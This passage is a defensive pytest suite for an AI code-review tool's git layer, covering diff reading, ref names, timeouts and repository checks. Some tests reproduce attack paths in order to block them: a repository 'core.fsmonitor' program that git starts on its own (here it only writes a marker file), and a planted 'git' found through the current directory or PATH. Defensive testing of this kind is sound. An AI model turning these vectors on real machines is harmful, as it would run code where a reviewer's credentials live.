"""The git tools, against a real repository: every answer is an envelope, and a wrong branch is a sentence."""

from __future__ import annotations

import asyncio
import importlib
import os
import random
import re
import subprocess
import sys
import time
from pathlib import Path

import pytest
from conftest import (
    BASE,
    HEAD,
    HIDDEN,
    KEY_LINE,
    POINTER,
    SEPARATED,
    UNKNOWN_USER_REPO,
    UNRELATED,
    _branch_off_empty,
    _committed,
    _git_in,
    _git_shell,
    _link_on_branch,
    _link_staged,
    _script,
    branched,
    catalog,
    gathered,
    missing_objects,
    run_review,
    tool_context,
)

#: No git call can finish in a microsecond: this is a real timeout, the process started and killed.
NO_TIME = 1e-6


def _listed_and_shown(repo: Path, head: str, path: str) -> tuple[list[dict], str]:
    """What the chat's tools list on `head`, called in the order a model is told, and `path`'s diff as the review
    reads it: the chat's checks node gathers the change as the command does, over the scope the intake's first tool
    left in state."""
    model_tools = importlib.import_module("adk_review.judge.tools")
    context = tool_context()
    asyncio.run(model_tools.inspect_repository(str(repo), BASE, head, context))
    listed = asyncio.run(model_tools.changed_files(context))["files"]
    scope = context.state[importlib.import_module("adk_review.judge.agents").SCOPE]
    evidence = importlib.import_module("adk_review.collect.git").gather(scope)
    return listed, next(f["diff"] for f in evidence["files"] if f["path"] == path)


def _preflight(repo: str, base: str, head: str) -> dict:
    """The reviewer's own check of a repository and its two branches."""
    return importlib.import_module("adk_review.collect.git").preflight(repo, base, head)


def _twenty_lines(root: Path) -> Path:
    """`main` holding a twenty-line `pay.py`, and `change` adding one line in its middle: three lines of context
    either side, as git prints a diff for no one's settings."""
    repo = root / "repo"
    repo.mkdir()
    _git_in(repo, "init", "-q", "-b", BASE)
    _committed(repo, "pay.py", "".join(f"line_{n} = {n}\n" for n in range(20)), "base")
    _git_in(repo, "checkout", "-q", "-b", "change")
    text = (repo / "pay.py").read_text(encoding="utf-8").replace("line_10 = 10\n", "line_10 = 10\nadded = 1\n")
    _committed(repo, "pay.py", text, "one line")
    return repo


#: Git LFS's filter as a person's own config defines it, which a review leaves out: git then holds another text than the
#: file on disk.
LFS = ("-c", "filter.lfs.clean=git hash-object --stdin", "-c", "filter.lfs.smudge=cat")


def _filtered(root: Path, where: str, line: str) -> Path:
    """A repository whose `data.py` has that filter by the attributes `line` in the file `where`: on `change` a second
    text of it staged, which on disk alone holds a token, and the index calls the file up to date."""
    repo = root / "repo"
    repo.mkdir()
    _git_in(repo, "init", "-q", "-b", BASE)
    (repo / where).parent.mkdir(exist_ok=True)
    (repo / where).write_text(line, encoding="utf-8", newline="\n")
    (repo / "data.py").write_text("x = 1\n", encoding="utf-8", newline="\n")
    _git_in(repo, *LFS, "add", ".")
    _git_in(repo, *LFS, "commit", "-qm", "base")
    _git_in(repo, "checkout", "-q", "-b", "change")
    (repo / "data.py").write_text('token = "on disk alone"\n', encoding="utf-8", newline="\n")
    _git_in(repo, *LFS, "add", "data.py")
    old = time.time() - 60  # git trusts a file's stat data once it is older than its index
    os.utime(repo / "data.py", (old, old))
    _git_in(repo, *LFS, "update-index", "--refresh")
    return repo


#: A person's own git settings that each changed what the review read, measured before: no context lines, no `a/`
#: and `b/` in the header, or every Python file read as binary, so the gates saw no added line at all.
THEIR_SETTINGS = {
    "GIT_DIFF_OPTS=-u0 in the shell": lambda _repo, _home, env: env.setenv("GIT_DIFF_OPTS", "-u0"),
    "diff.context=0 in their global config": lambda _repo, home, _env: (home / ".gitconfig").write_text(
        "[diff]\n\tcontext = 0\n\tnoprefix = true\n", encoding="utf-8"
    ),
    "*.py -diff in their attributes file": lambda _repo, home, _env: (
        (home / ".config" / "git").mkdir(parents=True),
        (home / ".config" / "git" / "attributes").write_text("*.py -diff\n", encoding="utf-8"),
    ),
    "diff.context=0 in the repository's own config": lambda repo, _home, _env: (
        _git_in(repo, "config", "diff.context", "0"),
        _git_in(repo, "config", "diff.noprefix", "true"),
    ),
}


class TestNoOnesSettings:
    """What git prints for a review is git's default, whoever runs it: every inherited `GIT_*` variable left out, no
    global or system config, no attributes file but the clone's own, and the diff read through plumbing, which no
    display setting of the repository's own reaches."""

    @pytest.mark.parametrize("setting", THEIR_SETTINGS)
    def test_a_diff_reads_the_same_whatever_their_settings(self, setting: str, tmp_path: Path, monkeypatch) -> None:
        repo, home = _twenty_lines(tmp_path), tmp_path / "home"
        home.mkdir()
        monkeypatch.setenv("HOME", str(home))
        monkeypatch.delenv("XDG_CONFIG_HOME", raising=False)
        _files, theirs_unset = _listed_and_shown(repo, "change", "pay.py")
        THEIR_SETTINGS[setting](repo, home, monkeypatch)
        _files, diff = _listed_and_shown(repo, "change", "pay.py")
        assert diff.startswith("diff --git a/pay.py b/pay.py") and "Binary files" not in diff, diff
        assert diff == theirs_unset, diff
        plain = gathered(repo, "change", guidelines=False)["pay.py"]["diff"]
        assert sum(line.startswith(" ") for line in plain.splitlines()) == 6, "git's three lines, for the rules"

    def test_a_checkout_written_with_crlf_reads_the_diff_its_blobs_hold(self, tmp_path: Path) -> None:
        """Read by review on a Windows checkout, where `core.autocrlf=true` writes CRLF over blobs of LF: the review
        left the person's config out, so git read `autocrlf` off, and a checked-out file its index called up to date
        was diffed in place of its blob, every line of it changed. Measured on a branch of 35 modified files: all 35
        read so, one of them 248 lines removed and 243 added where it changed 6 and 1, and 11 files past the guidelines'
        cap. Only a file the index trusts reads so, which a `git status` made of it, and any editor makes one."""
        repo = _twenty_lines(tmp_path)
        _files, lf = _listed_and_shown(repo, "change", "pay.py")
        (repo / "pay.py").unlink()
        _git_in(repo, "-c", "core.autocrlf=true", "checkout", "-f", "pay.py")  # as Windows writes it, on any system
        assert b"\r\n" in (repo / "pay.py").read_bytes(), "the checkout holds CRLF over blobs of LF"
        old = time.time() - 60  # git trusts a file's stat data once it is older than its index
        os.utime(repo / "pay.py", (old, old))
        _git_in(repo, "-c", "core.autocrlf=true", "update-index", "--refresh")
        _files, crlf = _listed_and_shown(repo, "change", "pay.py")
        assert crlf == lf, crlf

    def test_a_checked_out_file_a_filter_rewrites_is_read_as_its_blob_holds_it(self, tmp_path: Path) -> None:
        """Read by review: Git LFS and git-crypt define their filter in a person's own config, which the review leaves
        out, so a checked-out file the index called up to date was diffed in place of its blob. A token the commit
        never held, only the file on disk, was reported, exit 1, with that branch checked out and not with another. A
        review of commits reads no index at all, so git reads each blob as the commit holds it. With no committed
        attribute read, only the clone's own attributes can turn conversion off, which is where git reads the disk."""
        repo = _filtered(tmp_path, ".git/info/attributes", "* -text\ndata.py filter=lfs\n")
        _git_in(repo, *LFS, "commit", "-qm", "head")
        blob = _git_in(repo, "show", "change:data.py")
        _files, shown = _listed_and_shown(repo, "change", "data.py")
        assert f"+{blob}" in shown.splitlines() and "on disk alone" not in shown, shown

    def test_a_staged_file_a_filter_rewrites_is_read_as_the_commit_will_hold_it(self, tmp_path: Path) -> None:
        """Measured: Git LFS's own line in `.gitattributes` turns conversion off, `-text`, and under `--staged` git then
        read the file on disk in place of the pointer the index holds, a token the commit will never hold among its
        lines. With no committed attribute read, git reads the index's blob, as a review of the commit will."""
        repo = _filtered(tmp_path, ".gitattributes", "data.py filter=lfs diff=lfs merge=lfs -text\n")
        git = importlib.import_module("adk_review.collect.git")
        (entry,) = git.collect_evidence(str(repo), None, "HEAD", staged=True, guidelines=False)["files"]
        assert [added for _at, added in entry["added"]] == [_git_in(repo, "cat-file", "-p", ":data.py")], entry["diff"]

    def test_the_history_a_push_sends_is_read_as_its_commits_hold_it(self, tmp_path: Path) -> None:
        """Read by review: the pre-push hook's read of each commit's patch ran under the person's own index, and where
        the repository's `.git/info/attributes` turns conversion off, git read a checked-out file in place of its blob,
        as a branch's diff was read before. It reads no index either."""
        repo = _filtered(tmp_path, ".git/info/attributes", "* -text\ndata.py filter=lfs\n")
        _git_in(repo, *LFS, "commit", "-qm", "head")
        history = importlib.import_module("adk_review.collect.history")
        head, blob = _git_in(repo, "rev-parse", "HEAD"), _git_in(repo, "show", "HEAD:data.py")
        added = history._added_by(str(repo), [head], f"--attr-source={history._empty_tree(str(repo))}")
        assert "on disk alone" not in str(added) and blob in str(added), added

    @pytest.mark.parametrize("staged", [False, True])
    def test_a_moved_file_is_listed_as_moved_whatever_attributes_are_checked_out(
        self, staged: bool, tmp_path: Path
    ) -> None:
        """Read by review, and reproduced: git measures a move by the attributes of the files on disk, and the listing
        read them still. With `*.py -diff` there, a module moved with new line ends was listed as one removed and one
        added, each of its lines new: a review of the same two commits gave exit 1 with one branch checked out, and
        exit 0 with another."""
        lines = [f"value_{n} = {n}" for n in range(60)]
        moved = "".join(line + ("\n" if n < 25 else "\r\n") for n, line in enumerate(lines))
        repo = branched(tmp_path, {"conf.py": "\n".join(lines) + "\n"}, {"settings.py": moved})
        _git_in(repo, "rm", "-q", "conf.py")
        _git_in(repo, "commit", "-q", "--amend", "-m", "moved")
        if staged:  # its commit undone, the change left in the index
            _git_in(repo, "reset", "-q", "--soft", BASE)
        (repo / ".gitattributes").write_text("*.py -diff\n", encoding="utf-8", newline="\n")
        git = importlib.import_module("adk_review.collect.git")
        scope = git.preflight_staged(str(repo)) if staged else git.preflight(str(repo), BASE, "change")
        assert [(entry["status"], entry["path"]) for entry in git.list_changed(scope)] == [("R", "settings.py")]

    def test_a_variable_naming_another_repositorys_refs_is_never_inherited(
        self, tmp_path: Path, demo_repo: Path, monkeypatch
    ) -> None:
        """git 2.54's `GIT_REFERENCE_BACKEND` outranks the repository's own config: measured, it answered another
        repository's commit for `main`. A list of variables to leave out missed it; leaving out every `GIT_*` does
        not."""
        repo = _twenty_lines(tmp_path)
        ours = _git_in(repo, "rev-parse", BASE)  # before the variable: the test's own git inherits it too
        monkeypatch.setenv("GIT_REFERENCE_BACKEND", f"files://{demo_repo}/.git")
        context = tool_context()
        out = asyncio.run(
            importlib.import_module("adk_review.judge.tools").inspect_repository(str(repo), BASE, "change", context)
        )
        assert out["status"] == "success" and out["base_sha"] == ours, out


def test_a_tools_docstring_speaks_to_the_model_in_words() -> None:
    """ADK sends a tool's docstring to the model as it is written. Measured by review: `show_diff` told the model its
    diff was "capped at DIFF_CAP_CHARS", a name only the code knows; the cap is a number the model can use."""
    import re

    model_tools = importlib.import_module("adk_review.judge.tools")
    for tool in (model_tools.inspect_repository, model_tools.changed_files):
        assert not re.findall(r"\b[A-Z][A-Z0-9]*_[A-Z0-9_]+\b", tool.__doc__), (tool.__name__, tool.__doc__[:120])


def test_preflight_names_each_ref_as_git_reads_it_and_refuses_what_names_none(tmp_path: Path, monkeypatch) -> None:
    """A commit moves a branch, so a hand-off names one to commit on only where the head names it as itself, in any
    spelling. Read by review: guessed from the ref a name resolved through, `feature~1` passed for `feature`, and
    `HEAD`, `heads/feature` and `refs/heads/feature` did not. Named in full, which no tag of its name makes ambiguous:
    read by review, `x` was refused as ambiguous where the hand-off's check pasted it, a tag named `x` too."""
    from adk_review.collect.git import _branch, _full_ref, preflight

    repo = tmp_path / "repo"
    repo.mkdir()
    _git_in(repo, "init", "-q", "-b", BASE)
    _committed(repo, "a.py")
    _git_in(repo, "checkout", "-q", "-b", "feature")
    tip = _committed(repo, "b.py")
    _git_in(repo, "tag", "v1")
    _git_in(repo, "branch", "x")
    _git_in(repo, "tag", "x")
    spellings = {"feature", "heads/feature", "refs/heads/feature", "HEAD"}
    others = ["feature~0", tip, "v1", f"{BASE}..feature"]  # a range: git answers it, and exit 1
    heads = [*spellings, *others, "heads/x", "refs/heads/x"]
    named = {head: _branch(str(repo), head, _full_ref(str(repo), "head branch", head)) for head in heads}
    expected = dict.fromkeys(spellings, "refs/heads/feature") | dict.fromkeys(others, "")
    assert named == expected | dict.fromkeys(["heads/x", "refs/heads/x"], "refs/heads/x"), named
    assert preflight(str(repo), BASE, "HEAD")["branch"] == "refs/heads/feature", "as `preflight` answers it"
    assert preflight(str(repo), BASE, "refs/heads/x")["status"] == "success", "the name it gives is one it takes"
    _git_in(repo, "tag", "refs/heads/x", BASE)  # a fork's tag so named: git reads a full name as itself first
    _git_in(repo, "tag", "refs/heads/gone", BASE)  # where no branch has the full name, git reads the tag
    assert preflight(str(repo), BASE, "refs/heads/gone")["head_ref"] == "refs/tags/refs/heads/gone", (
        "read by review: read as itself alone, the tag git read went unnamed in the report"
    )
    named = preflight(str(repo), BASE, "refs/heads/x")
    assert named["status"] == "success" and named["head_ref"] == "refs/heads/x", (
        "read by review: refused as ambiguous where a hand-off names a branch in full, and read through the tag"
    )
    assert named["branch"] == "refs/heads/x", "read by review: git, asked, named none, and a fix went to a new branch"
    for flag in ("-x", "--ignore-case", "^main"):  # read by review: a flag reached git, and `^main` named a sha
        said = preflight(str(repo), flag, "feature")["error_message"]
        assert said.startswith(f"base branch {flag!r} is no branch name") and "fetch" not in said, (
            "read by review: told to fetch a name no branch can have"
        )
    said = preflight(str(repo), f"{BASE}~5", "feature")["error_message"]  # a revision past the history it holds
    assert "does not exist" in said and "no branch name" not in said, "read by review: a revision said to be no name"
    said = preflight(str(repo), f"{BASE}..feature", "feature")["error_message"]  # a range, which no ref's name holds
    assert said.startswith(f"base branch '{BASE}..feature' is no branch name"), "read by review: told to fetch a range"
    for bad in ("feat/", "x.lock", "a//b"):  # names `git check-ref-format` refuses: read by review, told to fetch them
        assert preflight(str(repo), bad, "feature")["error_message"].startswith(
            f"base branch {bad!r} is no branch name"
        )
    # A commit git cannot read also exits 128, and says so: read by review, it was called missing. A clone of its own
    # objects, so the original stays whole.
    corrupt = tmp_path / "corrupt"
    _git_in(tmp_path, "clone", "-q", "--no-hardlinks", str(repo), str(corrupt))
    sha = _git_in(corrupt, "rev-parse", "origin/feature")
    (stored := corrupt / ".git" / "objects" / sha[:2] / sha[2:]).chmod(0o644)
    stored.write_bytes(b"garbage")
    for head in ("origin/feature", "origin/feature~1"):  # read by review: a walk through it exits 1, and said so too
        said = preflight(str(corrupt), f"origin/{BASE}", head)["error_message"]
        assert "does not exist" not in said and "rev-parse failed" in said, (head, said)
    from adk_review.collect.git import _environment

    assert _environment(str(repo))["LC_ALL"] == "C", "read by review: proven only where German was installed"
    monkeypatch.setenv("LC_ALL", "de_DE.UTF-8")  # read by review: git's `Fehler:` read as no error, the commit missing
    said = preflight(str(corrupt), f"origin/{BASE}", "origin/feature")["error_message"]
    assert "does not exist" not in said and "rev-parse failed: error:" in said, said
    said = preflight(str(repo), f"{BASE}@{{9}}", "feature")["error_message"]  # past its reflog: git's exit 128
    assert "Name a commit it holds" in said and "exit 128" not in said, "read by review: it named no step to take"
    _git_in(repo, "checkout", "-q", "--detach")
    assert preflight(str(repo), BASE, "HEAD")["branch"] == "", "a detached head, as CI checks out, is no branch"


class TestInspectRepository:
    def test_a_missing_branch_is_an_error_envelope_not_an_exception(self, demo_repo: Path) -> None:
        """The commonest typo. Measured by coverage: the reviewer answered it in no test."""
        model_tools = importlib.import_module("adk_review.judge.tools")
        context = (tool_context(),)
        out = asyncio.run(model_tools.inspect_repository(str(demo_repo), "main", "feature/does-not-exist", *context))
        assert out["status"] == "error" and "feature/does-not-exist" in out["error_message"], out

    def test_a_branch_that_adds_nothing_is_no_scope_and_says_so(self, demo_repo: Path) -> None:
        """Read by an audit, and reproduced: chat confirmed `main` against `main`, and its review said DEGRADED, every
        check unable to look, after a model call, where the command answers the same scope with "no change to
        review", exit 2, and no call. The tool now answers it so, and confirms no scope."""
        model_tools = importlib.import_module("adk_review.judge.tools")
        scope = importlib.import_module("adk_review.judge.agents").SCOPE
        context = tool_context()
        out = asyncio.run(model_tools.inspect_repository(str(demo_repo), "main", "main", context))
        assert out == {"status": "error", "error_message": "'main' adds nothing to 'main': no change to review"}
        assert context.state[scope] is None

    def test_a_directory_that_is_not_a_repository_is_named(self, tmp_path: Path) -> None:
        model_tools = importlib.import_module("adk_review.judge.tools")
        context = (tool_context(),)
        out = asyncio.run(model_tools.inspect_repository(str(tmp_path), "main", "main", *context))
        assert out["status"] == "error" and "not a git repository" in out["error_message"], out

    def test_a_home_of_a_user_this_machine_does_not_know_is_an_error_envelope(self) -> None:
        """`~name` for a user that does not exist is left as typed, so the repository check answers; `Path.expanduser`
        raised here once, and a tool never raises at the model."""
        model_tools = importlib.import_module("adk_review.judge.tools")
        context = (tool_context(),)
        out = asyncio.run(model_tools.inspect_repository(UNKNOWN_USER_REPO, "main", "main", *context))
        assert out["status"] == "error" and UNKNOWN_USER_REPO in out["error_message"], out


class TestTheScopeLivesInState:
    """One tool's answer is the next tool's boundary: `inspect_repository` leaves the scope it confirmed in
    session state, and `changed_files` reads it and takes no repository at all. Measured in
    chat mode before this: every tool resolved the repository again, twenty-nine git processes where nine would do."""

    def test_a_long_list_of_changed_files_is_cut_where_a_model_reads_it_and_whole_where_code_does(
        self, demo_repo: Path, monkeypatch
    ) -> None:
        """Every string a model reads is capped. Measured before: the list was not, so a change of thousands of files
        filled the context with paths. The cut is named; the count and `show_diff`'s allowlist stay whole."""
        model_tools = importlib.import_module("adk_review.judge.tools")
        monkeypatch.setattr(model_tools, "LISTED_MAX_CHARS", len("src/payments/charge.py") + 1)
        context = tool_context()
        assert asyncio.run(model_tools.inspect_repository(str(demo_repo), BASE, HEAD, context))["status"] == "success"
        out = asyncio.run(model_tools.changed_files(context))
        assert [f["path"] for f in out["files"]] == ["src/payments/charge.py"] and out["count"] == 4, out
        assert out["cut"].startswith("3 more file(s) not listed"), out

    def test_a_failed_call_clears_the_scope_never_the_conversations_repository(self, demo_repo: Path) -> None:
        """The guardrail holds a conversation to the repository it first confirmed; a call that fails after it must
        not free the model to name another."""
        model_tools, agents = (importlib.import_module(f"adk_review.judge.{name}") for name in ("tools", "agents"))
        context = tool_context()
        assert asyncio.run(model_tools.inspect_repository(str(demo_repo), BASE, HEAD, context))["status"] == "success"
        assert (
            asyncio.run(model_tools.inspect_repository(str(demo_repo), BASE, "no-such-branch", context))["status"]
            == "error"
        )
        assert context.state[agents.SCOPE] is None and context.state[agents.REPOSITORY] == str(demo_repo)

    def test_a_renamed_file_is_read_as_the_lines_it_moved_and_changed(self, hostile_repo: Path) -> None:
        """Measured before: `show_diff` read a rename by its new path alone, so a renamed file with one change read
        as every line added, the change among them unmarked."""
        files, diff = _listed_and_shown(hostile_repo, "renamed", "money_rates.py")
        assert files == [{"path": "money_rates.py", "status": "R", "old": "rates.py"}]
        assert "rename from rates.py" in diff and "new file mode" not in diff, diff[:400]
        assert [line for line in diff.splitlines() if line.startswith("+") and not line.startswith("+++")] == [
            "+added = 1"
        ]

    def test_a_rename_reads_its_own_pair_even_where_its_old_name_is_now_a_folder(self, hostile_repo: Path) -> None:
        """Measured before: `a` renamed to `b.py` beside a new `a/x.py` holding a key, and `-- a b.py` matched
        everything under `a/` too, so `b.py`'s diff carried `a/x.py`'s key, a finding at a line `b.py` never had."""
        _files, diff = _listed_and_shown(hostile_repo, "folded", "notes.txt")
        assert "rename from notes.md" in diff and "notes.md/x.py" not in diff and "AKIA" not in diff, diff
        evidence = importlib.import_module("adk_review.collect.git").collect_evidence(str(hostile_repo), BASE, "folded")
        moved = next(f for f in evidence["files"] if f["path"] == "notes.txt")
        assert "notes.md/x.py" not in moved["diff"] and moved["added"] == [], moved

    @pytest.mark.parametrize("variable", ["GIT_LITERAL_PATHSPECS", "GIT_ICASE_PATHSPECS", "GIT_GLOB_PATHSPECS"])
    def test_a_path_is_read_as_itself_whatever_the_shell_says_of_pathspecs(
        self, variable: str, hostile_repo: Path, monkeypatch
    ) -> None:
        """git reads four variables that change what a path means; the reviewer's own run is the one it asked for.
        Measured before: `GIT_ICASE_PATHSPECS=1` gave `a.py`'s diff `A.py`'s lines too."""
        monkeypatch.setenv(variable, "1")
        _files, diff = _listed_and_shown(hostile_repo, "twins", "t.py")
        assert "+lower = 1" in diff and "AKIA" not in diff, diff

    def test_a_backslash_in_a_name_is_part_of_the_name(self, hostile_repo: Path) -> None:
        """Git for Windows reads `\\` in a pathspec as a folder's separator unless the path is from the top: a branch
        made elsewhere with `cfg\\keys.py` beside `cfg/keys.py` had the second's diff shown for the first, and the key
        in the first read by no gate and no lane."""
        _files, diff = _listed_and_shown(hostile_repo, "backslash", "cfg\\keys.py")
        assert "AKIA" in diff and "slash = 1" not in diff, diff
        specs = importlib.import_module("adk_review.collect.git")._literally("cfg\\keys.py")
        assert all(spec.startswith(":(top,") for spec in specs), "from the top, git leaves a path as spelled"


def test_a_stop_ends_each_program_running_and_each_started_after_it(monkeypatch) -> None:
    """A stopped review ends each program it runs, git, ruff and pyrefly, whatever thread waits on it: no signal
    reaches a thread, and the review waited for the program to end. One a thread starts after the stop ends at once:
    a rule's thread can reach its next tool before the stop reaches the thread."""
    git = importlib.import_module("adk_review.collect.git")
    monkeypatch.setattr(git, "_RUNNING", set())
    monkeypatch.setattr(git, "_STOPPED", False)
    sleeps = [sys.executable, "-c", "import time; time.sleep(30)"]
    with git.started(sleeps) as running:
        git.stop_programs()
        assert running.wait(timeout=10) != 0, "stopped as it ran"
    with git.started(sleeps) as later:
        assert later.wait(timeout=10) != 0, "stopped as it started"
    assert not git._RUNNING, "none is held once it ended"


class TestGitPastItsTimeout:
    """Every git call carries a timeout, and a call past it is killed. Measured before this: `TimeoutExpired` rose
    through every tool, at the model, and through every command as a traceback. And several helpers read git's
    answer without its exit code, so a timeout answered as an empty one would have read as an empty change."""

    def test_every_tool_answers_a_timeout_with_an_envelope_naming_it(self, demo_repo: Path, monkeypatch) -> None:
        git, model_tools = (
            importlib.import_module(name) for name in ("adk_review.collect.git", "adk_review.judge.tools")
        )
        context = tool_context()
        scope = (str(demo_repo), BASE, HEAD, context)
        assert asyncio.run(model_tools.inspect_repository(*scope))["status"] == "success"
        monkeypatch.setattr(git, "GIT_TIMEOUT_S", NO_TIME)
        # `changed_files` before the preflight, which clears the scope it fails.
        answers = [asyncio.run(model_tools.changed_files(context)), asyncio.run(model_tools.inspect_repository(*scope))]
        assert all(a["status"] == "error" and "did not answer within" in a["error_message"] for a in answers), answers

    def test_every_command_names_a_timeout_and_exits_2_before_any_model(
        self, demo_repo: Path, monkeypatch, cli, capsys
    ) -> None:
        monkeypatch.setattr(importlib.import_module("adk_review.collect.git"), "GIT_TIMEOUT_S", NO_TIME)
        assert run_review(cli, demo_repo) == 2
        err = capsys.readouterr().err
        assert "did not answer within" in err and "Traceback" not in err, err

    @pytest.mark.skipif(os.name != "nt", reason="off Windows `run` never read a killed command's output to its end")
    def test_a_timeout_stops_what_the_command_started_too(self, monkeypatch) -> None:
        """Git for Windows' `git.exe` runs the real git as its child. `subprocess.run` kills the first and then, on
        Windows, reads the output to its end, which the child holds open: a git past its timeout hung the review.
        A command that starts a child holding its output stands in for it."""
        git = importlib.import_module("adk_review.collect.git")
        monkeypatch.setattr(git, "GIT_TIMEOUT_S", 1)
        child = "import time; time.sleep(20)"
        parent = f"import subprocess, sys, time; subprocess.Popen([sys.executable, '-c', {child!r}]); time.sleep(20)"
        started = time.monotonic()
        with pytest.raises(subprocess.TimeoutExpired):
            git._run([sys.executable, "-c", parent], dict(os.environ))
        assert time.monotonic() - started < 10, "waited for the child, not the timeout"

    def test_finding_a_program_writes_no_environment_variable_off_windows(self, monkeypatch) -> None:
        """Read by a code review: each first lookup set a variable only Windows reads, from whatever thread looked,
        as the front end's opener does from a worker, and off Windows a write to the environment races a read."""
        git = importlib.import_module("adk_review.collect.git")
        monkeypatch.delenv("NoDefaultCurrentDirectoryInExePath", raising=False)
        git._found.cache_clear()  # looked up now: never an answer cached before
        git.on_path("no-such-program-here")
        assert os.environ.get("NoDefaultCurrentDirectoryInExePath") == ("1" if os.name == "nt" else None)

    def test_git_is_found_on_path_never_in_the_current_directory(self, tmp_path, monkeypatch) -> None:
        """Windows looks for a program in the current directory before PATH, and the current directory can be the
        checkout under review: its own `git.exe` would run. Git is run by its full path, as PATH finds it."""
        git = importlib.import_module("adk_review.collect.git")
        program = tmp_path / ("git.exe" if os.name == "nt" else "git")  # a program of that name, empty: never run
        program.touch()
        program.chmod(0o755)
        monkeypatch.chdir(tmp_path)
        git._found.cache_clear()  # looked up now, from here: never an answer cached before
        found = Path(git.on_path("git"))  # lent to the lint rule too
        assert found.is_absolute() and found.parent != tmp_path, found

    def test_a_relative_or_empty_path_entry_is_never_searched(self, tmp_path, monkeypatch) -> None:
        """An empty entry of PATH, or a relative one such as `.`, names the current directory, which can be the
        checkout under review. Measured before: with `PATH=.:…`, the preflight ran a `git` from the folder the review
        started in."""
        git = importlib.import_module("adk_review.collect.git")
        program = tmp_path / ("git.exe" if os.name == "nt" else "git")  # a program of that name, empty: never run
        program.touch()
        program.chmod(0o755)
        monkeypatch.chdir(tmp_path)
        monkeypatch.setenv("PATH", os.pathsep.join([".", "", "bin", os.environ.get("PATH", "")]))
        git._found.cache_clear()
        found = Path(git.on_path("git"))
        assert found.is_absolute() and found.parent != tmp_path, found

    def test_a_folder_whose_git_is_no_repository_is_refused_never_its_parent_reviewed(self, tmp_path) -> None:
        """A `.git` that is no repository, an empty folder say, sends git looking further up. Measured before: the
        review read the outer repository's commits under the inner folder's name."""
        outer, inner = tmp_path / "outer", tmp_path / "outer" / "inner"
        inner.mkdir(parents=True)
        for args in (["init", "-q", "-b", "main"], ["commit", "-q", "--allow-empty", "-m", "the outer one's"]):
            _git_in(outer, *args)
        (inner / ".git").mkdir()
        resolved = _preflight(str(inner), "main", "main")
        assert resolved["status"] == "error" and "is no repository's top" in resolved["error_message"], resolved

    def test_a_repository_typed_in_another_case_is_its_top_where_the_file_system_ignores_case(
        self, demo_repo: Path
    ) -> None:
        """Measured before: the top git named and the folder typed were compared as strings, so on macOS a repository
        typed in another case was refused as no repository's top."""
        other = str(demo_repo).swapcase()
        if not Path(other).is_dir():
            pytest.skip("this file system tells letter cases apart")
        assert _preflight(other, BASE, HEAD)["status"] == "success"

    @pytest.mark.skipif(os.name == "nt", reason="Windows drops a folder name's closing space and holds no tab")
    def test_a_repository_whose_folder_name_ends_in_a_space_is_its_top(self, tmp_path: Path) -> None:
        """A folder's name may end in a space, a tab or U+00A0, which git's answer trimmed loses. Measured by review:
        such a repository was refused as no repository's top, and the pre-push hook stopped every push from it."""
        for ending in (" ", "\t", chr(0xA0)):
            repo = _branch_off_empty(tmp_path / f"repo{ending}", "feature")
            assert _preflight(str(repo), BASE, "feature")["status"] == "success", repr(ending)

    # Guards RULE-004 in docs/project-records/HARD_RULES.md.
    def test_the_reviewed_repositorys_file_system_monitor_never_starts(self, tmp_path) -> None:
        """`core.fsmonitor` names a program git starts beside a diff. A branch cannot set it, but a repository someone
        prepared, or a workspace where the change's own code ran first, can. Measured before: `diff-tree` started it in
        the review's environment, provider keys and all. Git's own `status` starts it first, so the test shows the
        program can run here, on Windows through Git for Windows' `sh` as on the rest."""
        git = importlib.import_module("adk_review.collect.git")
        _git_shell()  # git runs the monitor through a POSIX shell; with none here, nothing is shown
        repo, marker = _branch_off_empty(tmp_path / "repo", "change"), tmp_path / "started"
        _committed(repo, "a.py")
        monitor = _script(tmp_path / "monitor.sh", f"echo started >> '{marker.as_posix()}'\n")
        _git_in(repo, "config", "core.fsmonitor", monitor.as_posix())
        _git_in(repo, "status", "--porcelain")
        assert marker.exists(), "git's own status started the monitor: it can run here"
        marker.unlink()
        git._git(str(repo), "diff-tree", "-r", "--name-only", "HEAD~1", "HEAD")
        git._git(str(repo), "diff-tree", "-r", "-p", "HEAD~1", "HEAD")
        assert not marker.exists(), "the repository's own monitor program ran"

    def test_git_not_on_path_is_a_named_error(self, demo_repo: Path, tmp_path, monkeypatch) -> None:
        """Measured before: with no git on PATH — Git for Windows can be installed for Git Bash alone — every
        command ended in a traceback and exit 1, the blocker's code."""
        model_tools = importlib.import_module("adk_review.judge.tools")
        monkeypatch.setenv("PATH", str(tmp_path))
        scope = (str(demo_repo), BASE, HEAD, tool_context())
        answer = asyncio.run(model_tools.inspect_repository(*scope))
        assert answer["status"] == "error" and "install git with its folder on PATH" in answer["error_message"], answer

    def test_a_diff_past_its_timeout_after_a_good_preflight_is_named_never_an_empty_change(
        self, demo_repo: Path, monkeypatch
    ) -> None:
        git = importlib.import_module("adk_review.collect.git")
        run = git._run

        def only_the_diff_times_out(argv, *args, **kwargs):
            if "diff-tree" in argv and "-p" in argv:  # one file's patch, never the list of changed files
                raise subprocess.TimeoutExpired(argv, NO_TIME)
            return run(argv, *args, **kwargs)

        monkeypatch.setattr(git, "_run", only_the_diff_times_out)
        out = git.collect_evidence(str(demo_repo), BASE, HEAD)
        assert out["status"] == "error" and "git diff-tree did not answer within" in out["error_message"], out


class TestGitThatFails:
    """A git call that fails is named, never read as an empty answer. Measured before this: the review
    approved, exit 0, a branch sharing no history with main (no merge base, so no file listed) and a partial clone
    whose origin had gone (every diff empty) — each carrying a change it had not read."""

    def test_every_tool_names_a_branch_sharing_no_history(self, unrelated_repo: Path) -> None:
        model_tools = importlib.import_module("adk_review.judge.tools")
        scoped = (tool_context(),)
        out = asyncio.run(model_tools.inspect_repository(str(unrelated_repo), BASE, UNRELATED, *scoped))
        assert out["status"] == "error" and "share no history" in out["error_message"], out
        assert set(out) == {"status", "error_message"}, "read by review: the command's mark, beside what chat is told"

    @pytest.mark.parametrize("clone", ["shallow_clone", "misled_clone"])
    def test_every_tool_refuses_a_shallow_clone(self, clone: str, request) -> None:
        """Before any merge base is asked for: at depth 1 `merge-base` answers 1, as for no shared history, and in
        the misled clone it answers with the wrong commit."""
        model_tools = importlib.import_module("adk_review.judge.tools")
        scoped = (tool_context(),)
        out = asyncio.run(model_tools.inspect_repository(str(request.getfixturevalue(clone)), BASE, HEAD, *scoped))
        assert out["status"] == "error" and "shallow clone" in out["error_message"], out
        assert "share no history" not in out["error_message"], out

    def test_every_command_names_a_branch_sharing_no_history(self, unrelated_repo: Path, cli, capsys) -> None:
